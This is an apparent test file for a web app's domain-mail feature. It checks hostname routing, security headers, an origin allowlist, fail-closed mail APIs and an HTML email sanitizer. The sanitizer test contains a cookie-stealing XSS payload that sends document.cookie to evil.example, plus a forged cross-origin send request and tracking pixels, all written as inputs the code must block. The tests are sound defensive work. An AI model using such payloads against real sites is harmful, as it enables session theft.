import test from "node:test";
import assert from "node:assert/strict";
import { NextRequest } from "next/server";
import {
  isMailHostname,
  isStudioWorkspaceHostname,
  publicReaderHref,
} from "../../src/lib/admin-routing";
import { isAdminLayoutPath, isMailLayoutPath } from "../../src/lib/layout";
import { isAllowedRequestOrigin } from "../../src/lib/security";
import { middleware } from "../../src/middleware";
import { GET as mailOverviewGet } from "../../src/app/api/mail/overview/route";
import { POST as mailSendPost } from "../../src/app/api/mail/send/route";
import { POST as mailboxesPost } from "../../src/app/api/mail/mailboxes/route";
import { DELETE as mailThreadsDelete } from "../../src/app/api/mail/threads/route";
import { buildSandboxedEmailDocument } from "../../src/components/mail/SandboxedEmailFrame";
import {
  getAvatarPalette,
  getSenderInitials,
} from "../../src/components/mail/types";

test("Domain Mail: mail.vnrscans.com hostname detection, layout isolation, and reader back-links", () => {
  assert.equal(isMailHostname("mail.vnrscans.com"), true);
  assert.equal(isMailHostname("mail.localhost:3000"), true);
  assert.equal(isMailHostname("vnrscans.com"), false);
  assert.equal(isStudioWorkspaceHostname("mail.vnrscans.com"), true);
  assert.equal(isStudioWorkspaceHostname("admin.vnrscans.com"), true);

  assert.equal(isMailLayoutPath("/mail"), true);
  assert.equal(isMailLayoutPath("/mail/settings"), true);
  assert.equal(isMailLayoutPath("/home"), false);
  assert.equal(isAdminLayoutPath("/mail"), true);

  assert.equal(
    publicReaderHref("/home", "mail.vnrscans.com"),
    "https://vnrscans.com/home"
  );
});

test("Domain Mail: middleware rewrites mail.vnrscans.com, blocks crawlers, and enforces private no-store", () => {
  const rootReq = new NextRequest("https://mail.vnrscans.com/", {
    headers: { host: "mail.vnrscans.com" },
  });
  const rootRes = middleware(rootReq);
  assert.equal(rootRes.headers.get("x-middleware-rewrite"), "https://mail.vnrscans.com/mail");
  assert.match(rootRes.headers.get("X-Robots-Tag") || "", /noindex/);
  assert.match(rootRes.headers.get("Cache-Control") || "", /no-store/);
  assert.equal(rootRes.headers.get("X-Frame-Options"), "DENY");

  const robotsReq = new NextRequest("https://mail.vnrscans.com/robots.txt", {
    headers: { host: "mail.vnrscans.com" },
  });
  const robotsRes = middleware(robotsReq);
  assert.equal(robotsRes.status, 200);

  const readerReq = new NextRequest("https://mail.vnrscans.com/browse", {
    headers: { host: "mail.vnrscans.com" },
  });
  const readerRes = middleware(readerReq);
  assert.equal(readerRes.status, 307);
  assert.equal(readerRes.headers.get("location"), "https://vnrscans.com/browse");
});

test("Domain Mail: Origin allowlist permits https://mail.vnrscans.com and blocks spoofed origins", () => {
  const validReq = new Request("https://mail.vnrscans.com/api/mail/send", {
    method: "POST",
    headers: { origin: "https://mail.vnrscans.com" },
  });
  assert.equal(isAllowedRequestOrigin(validReq), true);

  const evilReq = new Request("https://mail.vnrscans.com/api/mail/send", {
    method: "POST",
    headers: { origin: "https://mail.vnrscans.com.attacker.example" },
  });
  assert.equal(isAllowedRequestOrigin(evilReq), false);
});

test("Domain Mail: /api/mail/* endpoints fail closed on unauthenticated and untrusted-origin requests", async () => {
  const unauthOverview = await mailOverviewGet(
    new Request("https://mail.vnrscans.com/api/mail/overview")
  );
  assert.ok([401, 503].includes(unauthOverview.status));

  const csrfSend = await mailSendPost(
    new Request("https://mail.vnrscans.com/api/mail/send", {
      method: "POST",
      headers: {
        origin: "https://evil.example",
        "content-type": "application/json",
      },
      body: JSON.stringify({
        fromAddress: "creator@vnrscans.com",
        to: ["victim@example.com"],
        subject: "CSRF",
        textBody: "Blocked",
      }),
    })
  );
  assert.ok([403, 503].includes(csrfSend.status));

  const unauthMailbox = await mailboxesPost(
    new Request("https://mail.vnrscans.com/api/mail/mailboxes", {
      method: "POST",
      headers: {
        origin: "https://mail.vnrscans.com",
        "content-type": "application/json",
      },
      body: JSON.stringify({
        localPart: "press",
        displayName: "Press",
      }),
    })
  );
  assert.ok([401, 503].includes(unauthMailbox.status));

  const unauthBulkDelete = await mailThreadsDelete(
    new Request(
      "https://mail.vnrscans.com/api/mail/threads?ids=11111111-1111-4111-8111-111111111111,22222222-2222-4222-8222-222222222222",
      { method: "DELETE", headers: { origin: "https://mail.vnrscans.com" } }
    )
  );
  assert.ok([401, 503].includes(unauthBulkDelete.status));
});

test("Domain Mail UI: SandboxedEmailFrame strips active XSS, blocks remote tracking pixels, and injects CSP-nonced ResizeObserver", () => {
  const maliciousHtml = `
    <div onclick="alert(1)">Hello Manoj</div>
    <script>fetch('https://evil.example/steal?c='+document.cookie)</script>
    <a href="javascript:alert(2)">Bad Link</a>
    <img src="https://tracker.example/open.gif" width="1" height="1" />
    <div style="background:url(https://tracker.example/bg.png)">Signature</div>
  `;

  const blocked = buildSandboxedEmailDocument({
    rawHtml: maliciousHtml,
    allowRemoteImages: false,
    renderDark: false,
    frameId: "frame-msg-1",
  });

  assert.equal(blocked.blockedRemoteAssets, 2);
  assert.doesNotMatch(blocked.srcDoc, /evil\.example/);
  assert.doesNotMatch(blocked.srcDoc, /onclick=/i);
  assert.doesNotMatch(blocked.srcDoc, /javascript:/i);
  assert.match(blocked.srcDoc, /script-src 'nonce-[a-zA-Z0-9]+'/);
  assert.match(blocked.srcDoc, /vnr-mail-frame-height/);

  const allowed = buildSandboxedEmailDocument({
    rawHtml: maliciousHtml,
    allowRemoteImages: true,
    renderDark: true,
    frameId: "frame-msg-1",
  });
  assert.equal(allowed.blockedRemoteAssets, 0);
  assert.match(allowed.srcDoc, /img-src https: data:/);

  assert.equal(getSenderInitials("Manoj Thapa", "manoj@gmail.com"), "MT");
  assert.equal(getSenderInitials(null, "creator@vnrscans.com"), "CR");
  const lightPalette = getAvatarPalette("creator@vnrscans.com", false);
  const darkPalette = getAvatarPalette("creator@vnrscans.com", true);
  assert.notEqual(lightPalette.backgroundColor, darkPalette.backgroundColor);
});
